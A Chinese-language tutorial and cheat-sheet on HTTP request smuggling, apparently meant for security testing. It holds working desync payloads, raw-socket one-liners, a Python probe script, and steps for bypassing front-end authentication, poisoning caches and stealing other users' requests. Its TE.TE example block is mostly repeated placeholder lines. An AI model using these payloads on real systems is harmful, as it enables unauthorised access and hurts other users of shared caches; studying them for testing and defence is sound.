---
title: HTTP 请求走私经典（CL/TE 差异利用）
categories: ["web"]
topics: ["请求走私", "Transfer-Encoding 混淆", "Content-Length 差异", "前置代理绕过", "缓存投毒"]
signals: ["Transfer-Encoding: chunked", "Content-Length", "CL.TE", "TE.CL", "GPOST"]
load_when: 发现前后端对同一请求的报文边界解释不一致，或需要借走私绕过前置代理的鉴权、限流与缓存
---

# HTTP 请求走私经典（CL/TE 差异利用）

> **适用版本**：HTTP/1.1 经反向代理（nginx / HAProxy / Varnish / Apache / CDN）转发的链路；HTTP/2 前端降级场景见「常见变体与绕过」。
> **最后更新**：2026-12-05
> **覆盖**：CL.TE、TE.CL、TE.TE、CL.CL、CL.0 的成因与构造，chunked 关键字与 chunk-size 的解析差异，利用链（绕过鉴权 / 缓存投毒 / 窃取请求），探测方法与工具。
> **参考**：RFC 9112 §6、RFC 7230 §3.3.3、PortSwigger「HTTP Desync」系列研究。

**目录**
- [识别与 Triage](#识别与-triage)
- [核心知识点](#核心知识点)
- [攻击链与解题流程](#攻击链与解题流程)
- [常见变体与绕过](#常见变体与绕过)
- [工具与脚本模板](#工具与脚本模板)
- [易错点与验证](#易错点与验证)
- [进阶方向](#进阶方向)
- [参考来源](#参考来源)

## 识别与 Triage

第一信号：**不属于本次请求的响应出现在本次请求的位置**。典型形态是 JSON API 收到一坨 `400 Bad Request` 的 HTML、`Unrecognized method GPOST`、或者同一 keep-alive 连接上第 2 个响应体等于第 1 个请求的 body。只要观察到一次响应错位，就应假设链路存在 desync，而不是「偶发 502」。

5 分钟命令清单（bash）：

```bash
# 0. 确认前端协议与链路（HTTP/1.1? h2? 有无 CDN）
curl -sI --http1.1 https://target/ | head -20

# 1. 探 TE 是否被接受：标准 chunked 请求应正常返回
printf 'POST / HTTP/1.1\r\nHost: target\r\nTransfer-Encoding: chunked\r\n\r\n0\r\n\r\n' \
  | openssl s_client -quiet -connect target:443 -servername target 2>/dev/null | head -5

# 2. timing 探针：CL.TE 时后端会一直等 chunk，前端早已回包
time (printf 'POST / HTTP/1.1\r\nHost: target\r\nContent-Length: 4\r\nTransfer-Encoding: chunked\r\n\r\n1\r\nA\r\n' \
  | openssl s_client -quiet -connect target:443 -servername target >/dev/null)

# 3. 双请求错位探针：第 2 个请求打不存在的路径，看响应归属
#    完整脚本见「工具与脚本模板」的 smuggle_probe.py
python3 smuggle_probe.py target 443 tls
```

| 现象 | 推断 |
| --- | --- |
| 第 2 个响应是第 1 个请求 body 的报错（如 `Invalid request`） | 后端按 TE 读了前端按 CL 划的边界 → 疑似 CL.TE |
| 请求挂起 20s+ 后 504 | 后端在等未到齐的 chunk，前端已按 CL 转发完毕 → CL.TE 的 timing 特征 |
| 发 `Transfer-Encoding: chunked` 直接被 400 且响应来自前端 | 前端严格拒绝 TE，考虑 TE.CL（前端认 TE 而后端认 CL 的概率低） |
| 同一连接第二个请求返回 404 而路径明明存在 | 上一个请求的尾巴被当成了请求行 → 已成功走私 |
| `Unrecognized method GPOST` | 经典的「偏移一位」证据：`G` 留在上一请求尾部 |
| 只有部分节点错位（CDN 命中 vs 回源） | 差异在 CDN 边缘与源站之间，需按 PoP 复测 |
| 响应头 `Server` 前后不一致 | 链路确有多个 HTTP 实现，走私面变大 |

## 核心知识点

### 报文边界由谁决定：CL 与 TE 的优先级

RFC 7230 §3.3.3 的规定很明确，冲突就出在实现没照做：

1. 同时出现 `Transfer-Encoding` 与 `Content-Length` 时，**必须忽略 CL**（并可拒绝该请求）。
2. `chunked` 必须是 TE 列表中的**最后一个**编码；`chunked` 出现多次即非法。
3. 多个 CL 值若不一致，**必须拒绝**；若一致可折叠为一个。
4. 无 CL 且无 TE 时，请求 body 长度为 0（对请求而言）。

真正的战场是「前端按规则 1 忽略 CL，后端没忽略」这类偏差。判定类型只需回答两个问题：**前端用什么算 body 长度、后端用什么算 body 长度**。

| 前端行为 | 后端行为 | 类型 | 后果 |
| --- | --- | --- | --- |
| 用 CL、忽略 TE | 用 TE、忽略 CL | CL.TE | 后端把 body 尾巴当成下一个请求 |
| 用 TE | 用 CL | TE.CL | 前端整包转发，后端只读 CL 字节，余下成为下一请求 |
| 都认 TE，但关键字解析不同 | — | TE.TE | 一侧把 TE 当非法头丢弃，退化为 CL/无 body |
| 都认 CL，但取「第一个」与「最后一个」不同 | — | CL.CL | 重复头导致长度错位 |
| 前端完全不看 body（GET/无 body） | 用 CL | CL.0 | 紧随其后的请求被后端当成 body 读走 |

### CL.TE：最小可复现报文

前端按 `Content-Length: 13` 只转发 13 字节，后端见到 `Transfer-Encoding: chunked` 后按 chunked 解析：

```http
POST / HTTP/1.1
Host: target
Content-Length: 13
Transfer-Encoding: chunked

0

SMUGGLED
```

长度算术（全部按 CRLF 计字节）：`0`(1) + CRLF(2) + CRLF(2) + `SMUGGLED`(8) = **13**。后端读到 `0\r\n\r\n` 认为 body 结束，把剩下的 `SMUGGLED` 留在缓冲区，与后端收到的下一个请求拼接，形成 `SMUGGLEDGET /...` 之类的畸形请求行 —— 这就是 `GPOST` 的来源（把 `G` 留在尾部、让下一个请求变成 `POST`）。

### TE.CL：让后端只读一小段

前端认 TE 会转发整个 chunked body，后端认 CL 只读前 4 字节：

```http
POST / HTTP/1.1
Host: target
Content-Length: 4
Transfer-Encoding: chunked

5c
GPOST / HTTP/1.1
Host: target
Content-Length: 15

x=1
0


```

`5c` 是 chunk 长度的十六进制（92），后端读 4 字节 `5c\r\n` 后结束本请求，剩下的 `GPOST ...` 成为下一个请求的开头。构造要点：**外层 CL 必须小于真正想留到下一请求的内容长度**，否则尾巴被吃掉。

### TE.TE：把 `chunked` 从某一侧「藏起来」

只要让一侧认不出 `chunked`，它就会忽略整个 TE 头、退回按 CL 处理，等价于制造 CL.TE 或 TE.CL。常见混淆形态：

```http
Transfer-Encoding: chunked
Transfer-Encoding: xchunked
Transfer-Encoding : chunked
Transfer-Encoding: chunked
Transfer-Encoding: x
Transfer-Encoding: chunked
Transfer-Encoding: identity
Transfer-Encoding: chunked
Transfer-Encoding: chunked
Transfer-Encoding:	chunked
Transfer-Encoding: chunked
Transfer-Encoding: chunked
Transfer-Encoding: chunked
Transfer-Encoding: chunked
Transfer-Encoding: chunked
Transfer-Encoding: chunked
Transfer-Encoding: chunked
Transfer-Encoding: chunked
Transfer-Encoding: chunked
Transfer-Encoding: chunked
```

（上块只是占位示意，真实用法是逐个变体单独试。）实际需要暴力枚举的维度：

| 维度 | 候选值 |
| --- | --- |
| 头名大小写 | `Transfer-Encoding` / `transfer-encoding` / `Transfer-encoding` |
| 冒号前空格 | `Transfer-Encoding:` / `Transfer-Encoding :` |
| 值前分隔符 | 空格、`\t`、`\x0b`、`\x0c`、多个空格 |
| 值本身 | `chunked` / `CHUNKED` / `xchunked` / `chunked\t` / `chunked ` / `identity, chunked` |
| 重复头 | 两个 TE（一真一假），前后端取不同者 |

### chunk-size 解析差异

即使双方都认 `chunked`，对 **chunk 大小行**的解析仍可能分歧：

| 变体 | 发送形态 | 差异点 |
| --- | --- | --- |
| 十六进制前缀 | `0x0` / `0X0` | 部分解析器接受 `0x` |
| 前导空白 | ` 5\r\n` | 部分把空白算入、部分跳过 |
| 扩展之间空格 | `5 ;ext=1\r\n` | `;` 前空白是否算 size 的终止 |
| 扩展内容 | `5;ext="a b"\r\n` | 引号/转义处理不一 |
| 超长数值 | `FFFFFFFFFFFFFF\r\n` | 溢出回绕或直接拒绝 |
| 负号 | `-1\r\n` | 少数实现当作无符号巨大值 |
| 结尾 chunk | `0\r\n\r\n` vs `0\r\n` | 少一个 CRLF 时一侧认为未结束 |

结论：**先确定 TE 关键字能否混淆成功，再决定是否值得去挖 chunk-size 层**。层数越多，可复现性越差。

### CL.CL、CL.0 与客户端侧 desync

- **CL.CL**：同时发两个不同的 `Content-Length`（如 `6` 与 `0`）。取第一个的实现会读 6 字节，取最后一个的读 0 字节 —— 直接产生错位，无需 TE 参与，绕过所有「TE 已禁用」的加固。
- **CL.0**：前端把请求当作「无 body」直接转发，后端却按 CL 去读 body。常用于前端只处理 `GET`/忽略 body 的路由，制造后端缓冲区污染。
- **客户端侧 desync（client-side desync）**：不需要中间代理，浏览器/客户端自己发一个带 CL 的请求给源站，源站在读完 body 前就响应，连接里残留的字节影响后续请求 —— 这是把走私从「有代理才有」推广到「任何复用连接」。

## 攻击链与解题流程

### Step 1：确认链路与版本指纹

- **目的**：判断前端/后端分别是哪种 HTTP 实现，决定优先试 CL.TE 还是 TE.CL。
- **命令**：
  ```bash
  curl -sI https://target/ | grep -iE '^(server|via|x-cache|x-served-by|x-powered-by)'
  curl -s -o /dev/null -w '%{http_version}\n' https://target/
  ```
- **前提**：能直连目标（或经同一代理）。
- **失败分支**：`Server` 被抹掉 → 改用错误响应页的排版特征、`Via` 头、TLS 指纹（JA3）推断；若前端是 h2，先降级到 HTTP/1.1 复测。

### Step 2：timing 探针定位 CL.TE / TE.CL

- **目的**：不依赖响应内容，仅凭延迟判断后端是否在等 body。
- **命令**：发「CL 很小、TE 声明 chunked」的请求，若响应在 ~1s 内返回而连接随后收到 504/超时，则后端在等 chunk（CL.TE）；反之发「CL 很大、body 很短」的请求，若 20s 后才超时，说明前端在按 TE 等待（TE.CL）。
- **前提**：目标允许 keep-alive 与足够长的 read timeout。
- **失败分支**：CDN 有统一的 60s 边缘超时，会掩盖后端超时 → 换更长的 body 使差异更早暴露，或改用 differential 响应探针。

### Step 3：differential 探针确认「响应归属」

- **目的**：拿到不依赖时间的证据。
- **命令**：在一条连接上先发走私请求，再发一个**必然触发特殊响应**的请求（如 `GET /404-does-not-exist` 或带非法 header 的请求），观察第二段响应是否变成 404/400。
- **前提**：两个请求必须走**同一条** TCP 连接，且中间没有负载均衡把第二请求分走。
- **失败分支**：响应仍正常 → 说明走私未生效，回到 Step 2 换变体；若第二请求被网关重置，改用「同路径不同参数」触发可区分响应。

### Step 4：武器化——绕过前端鉴权

- **目的**：利用「前端只看第一个请求」的特性访问受保护路由。
- **命令**：
  ```http
  POST / HTTP/1.1
  Host: target
  Content-Length: 5
  Transfer-Encoding: chunked

  0

  GET /admin HTTP/1.1
  Host: target
  ```
  前端认为这是 `POST /`（可能被 WAF 放行或由普通用户身份通过），后端则把 `GET /admin` 当独立请求处理并**继承前端的已认证上下文**。
- **前提**：前端对 `POST /` 不做严格鉴权、后端信任来自前端的连接。
- **失败分支**：后端仍要求 `Cookie` → 把完整头部塞进内层请求；若内层被后端 400，检查内层请求行后是否缺 `\r\n\r\n`。

### Step 5：武器化——缓存投毒与请求窃取，并控制影响面

- **目的**：把 desync 转成对第三方的影响（毒化静态资源、窃取他人请求），同时**不污染生产**。
- **命令**：毒化时让内层请求命中一个可缓存路径：
  ```http
  GET /static/app.js HTTP/1.1
  Host: target
  X-Ignore: X
  ```
  并确保内层请求的「剩余字节」构成完整响应体，使缓存键与受害者请求的键一致。
- **前提**：存在共享缓存且缓存键不包含被注入的头；测试环境可控。
- **失败分支**：缓存不缓存 404/非 200 → 换可缓存状态码；若污染影响到真实用户，**立即停止并向授权方报告**，用缓存清除接口或缓存键差异最小化复原。

## 常见变体与绕过

- **前缀走私（prefix smuggling）**：把 `GET /admin` 藏在合法请求的 body 前面，前端 ACL 只校验第一行，后端执行第二行。
- **CL.TE 的「双 CL」变体**：`Content-Length: 6` + `Content-Length: 0`，绕过禁用 TE 的加固。
- **Host 头与绝对 URI**：内层请求用绝对 URI（`GET http://internal/ HTTP/1.1`）让后端按另一个虚拟主机路由，绕过基于 Host 的鉴权。
- **路径规范化差异**：`/%2e%2e/admin`、`/./admin`、`//admin` 在前后端规范化不同，可与走私叠加。
- **H2.CL / H2.TE**：HTTP/2 前端把 `content-length` 原样转发给 HTTP/1.1 后端，或把 h2 头值里的 CRLF 在降级时变成真正的头/请求分隔；h2 中 `transfer-encoding` 本应禁止，但部分实现照样透传。
- **h2c 升级走私**：`Upgrade: h2c` 让前端切换到 h2，后端仍说 HTTP/1.1，两者对后续帧的解释分裂。
- **Request tunnelling**：用 `CONNECT` 或 `Upgrade: websocket` 建立隧道，绕过前端对隧道的检查。
- **Response queue poisoning**：不投毒缓存，只让后端响应队列错位，使受害者收到攻击者的响应（可用于窃取会话）。
- **与 WAF 交互**：WAF 只看第一个请求 → 内层 payload 完全跳过规则匹配；反之若 WAF 与后端解析不同，可制造「WAF 放行、后端执行」。

## 工具与脚本模板

### 依赖与版本

| 工具 | 版本 | 用途 |
| --- | --- | --- |
| curl | 8.x | 基线探测（注意：它不会替你构造畸形报文） |
| openssl | 3.x | `s_client` 直发原始字节，支持 TLS |
| python3 | 3.10+ | 自写 socket 探针，完全控制字节 |
| Burp Suite Pro | 2024.x+ | 配合扩展自动枚举变体 |
| HTTP Request Smuggler (BApp) | 3.x | 自动 scan / turbo intruder 模板 |
| defparam/smuggler | master | 批量变体扫描 |
| h2cSmuggler | 0.x | h2c 升级走私检测 |
| http2smugl | master | HTTP/2 层走私测试 |

可复制命令：

```bash
# TLS 下手发原始报文（注意 -quiet 会吞掉部分提示）
printf 'POST / HTTP/1.1\r\nHost: target\r\nContent-Length: 13\r\nTransfer-Encoding: chunked\r\n\r\n0\r\n\r\nSMUGGLED' \
  | openssl s_client -quiet -connect target:443 -servername target -ign_eof

# 明文 HTTP 下用 nc，-q 保证发完不立刻关连接
printf 'POST / HTTP/1.1\r\nHost: target\r\nContent-Length: 13\r\nTransfer-Encoding: chunked\r\n\r\n0\r\n\r\nSMUGGLED' \
  | nc -q 5 target 80
```

探针脚本（保持两个请求在同一连接、并把「响应归属」判据写死在输出里）：

```python
#!/usr/bin/env python3
# smuggle_probe.py HOST PORT [tls]
import socket, ssl, sys, time

HOST, PORT = sys.argv[1], int(sys.argv[2])
TLS = len(sys.argv) > 3 and sys.argv[3] == "tls"
host = HOST.encode()

inner = b"".join([
    b"GET /404-smuggle-probe HTTP/1.1\r\n",
    b"Host: " + host + b"\r\n\r\n",
])
first = b"".join([
    b"POST / HTTP/1.1\r\n",
    b"Host: " + host + b"\r\n",
    b"Content-Length: " + str(len(inner)).encode() + b"\r\n",
    b"Transfer-Encoding: chunked\r\n\r\n",
    b"0\r\n\r\n",
    inner,
])
victim = b"".join([
    b"GET / HTTP/1.1\r\n",
    b"Host: " + host + b"\r\n",
    b"Connection: keep-alive\r\n\r\n",
])

s = socket.create_connection((HOST, PORT), timeout=8)
if TLS:
    s = ssl.create_default_context().wrap_socket(s, server_hostname=HOST)
s.sendall(first + victim)
s.settimeout(3)
data = b""
try:
    while True:
        chunk = s.recv(65535)
        if not chunk:
            break
        data += chunk
except socket.timeout:
    pass
print(data.decode("latin-1", "replace"))
print("--- 判定：若出现两个以上 'HTTP/1.1' 且其中含 404-smuggle-probe，则走私成立")
```

## 易错点与验证

| 易错点 | 症状 | 验证方法 |
| --- | --- | --- |
| 用 curl 发畸形报文 | curl 自己重算 CL、丢弃冲突的 TE，报文根本没发出去 | 用 socket/`printf \| nc` 重发，抓 tcpdump 或 Burp 看实际字节 |
| CL 算错 1 个字节 | 内层请求行变成 `OST /admin` 或 `GET /admi` | 逐字节数 CRLF，用脚本 `len()` 生成而不是手写 |
| 每个探针都新建连接 | 后端缓冲区残留被丢弃，永远判不出走私 | 两个请求必须同一连接顺序发；探针之间留 0.5s |
| 把 504 当「不存在走私」 | CDN 统一超时掩盖后端等待 | 用 differential 响应（Step 3）而非时间做判据 |
| 误判「响应错位」 | 只是 HTTP/1.1 pipelining 被服务器乱序处理 | 关掉 pipelining，逐个请求等响应再发下一个做对照 |
| 污染了生产缓存 | 真实用户拿到毒化 JS | 只在授权环境复现；毒化后立刻用不同 query 键验证并清理 |
| `\r\n` 被中间层吃掉 | 内层请求变成正常 body，什么也没发生 | 用 `%0d%0a`、双写、或分段发送绕过输入过滤 |
| 用了 `Connection: close` | 后端关连接，走私字节随连接销毁 | 显式 `Connection: keep-alive`，并在内层请求里也保持 |

## 进阶方向

- **HTTP/2 特化**：伪头重复（两个 `:path`）、`CONTINUATION` 帧插队、h2 到 h1 降级时的头部折叠、`content-length` 与实际 DATA 帧长度不符。
- **gRPC / HTTP/2 网关**：Envoy/nginx grpc_pass 的 body 处理差异常被忽略。
- **缓存键与变体**：不只毒化 body，还能毒化 `Vary`、`Content-Type`、重定向目标。
- **连接池复用**：后端连接池在 desync 下会把一个用户的响应交给另一个用户（response queue poisoning 的生产版）。
- **自动化**：把变体枚举做成字典（头名×分隔符×值），用「响应差异哈希」做判定，跑在授权靶场上。
- **检测侧**：WAF/网关侧可用「同一连接内请求计数的期望值 vs 实际值」做异常检测，这是防守方的对应手段。

## 参考来源

1. PortSwigger — HTTP request smuggling（概念与实验） — https://portswigger.net/web-security/request-smuggling（访问于 2026-12-05）
2. PortSwigger Research — HTTP Desync Attacks: Request Smuggling Reborn — https://portswigger.net/research/http-desync-attacks-request-smuggling-reborn（访问于 2026-12-05）
3. PortSwigger Research — HTTP/2: The Sequel is Always Worse — https://portswigger.net/research/http2（访问于 2026-12-05）
4. RFC 9112 — HTTP/1.1（§6 Message Body） — https://www.rfc-editor.org/rfc/rfc9112.html（访问于 2026-12-05）
5. RFC 7230 §3.3.3 — Transfer-Encoding 与 Content-Length 的优先级 — https://www.rfc-editor.org/rfc/rfc7230#section-3.3.3（访问于 2026-12-05）
6. defparam/smuggler — 批量变体扫描脚本 — https://github.com/defparam/smuggler（访问于 2026-12-05）
7. PortSwigger/http-request-smuggler — Burp 扩展源码 — https://github.com/PortSwigger/http-request-smuggler（访问于 2026-12-05）
8. BishopFox/h2cSmuggler — h2c 升级走私检测 — https://github.com/BishopFox/h2cSmuggler（访问于 2026-12-05）
9. neex/http2smugl — HTTP/2 层走私测试工具 — https://github.com/neex/http2smugl（访问于 2026-12-05）
